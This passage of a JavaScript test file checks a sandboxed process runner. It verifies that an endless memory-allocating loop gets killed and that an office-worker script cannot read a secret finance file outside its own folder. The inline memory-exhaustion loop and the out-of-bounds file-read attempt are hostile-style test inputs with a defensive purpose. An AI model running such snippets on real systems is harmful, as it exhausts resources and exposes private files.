    const r = await runIsolated({ cmd: process.execPath, args: ['-e', 'const a = []; for (;;) a.push(new Uint8Array(16 << 20).fill(1))'], maxRssMiB: 200, timeoutMs: 20_000 })
    expect(r.killed).toBe('memory')
    expect(Date.now() - t0).toBeLessThan(10_000)
  })
  test('the office worker (bun) runs confined like the other converters: its own folder only, not the team folder', async () => {
    if (isolation() === 'none') { console.log('no sandbox on this machine: office worker isolation test skipped'); return }
    const script = await officeWorkerScript()
    const secret = path.join(A.team, 'groups/finance/budget.md')
    const read = `try { process.stdout.write(require('fs').readFileSync(${JSON.stringify(secret)}, 'utf8')) } catch (e) { process.stdout.write('refused ' + e.code) }`
    const r = await runIsolated({ cmd: process.execPath, args: ['-e', read], readPaths: [path.dirname(script)], timeoutMs: 10_000 })
    expect(r.stdout.toString()).not.toContain('CANARY')
    expect(r.stdout.toString()).toMatch(/^refused E(PERM|ACCES|NOENT)$/)
    const ok = await runIsolated({ cmd: process.execPath, args: ['-e', `process.stdout.write(String(require('fs').statSync(${JSON.stringify(script)}).size > 0))`], readPaths: [path.dirname(script)], timeoutMs: 10_000 })
    expect(ok.stdout.toString()).toBe('true')
  })
})
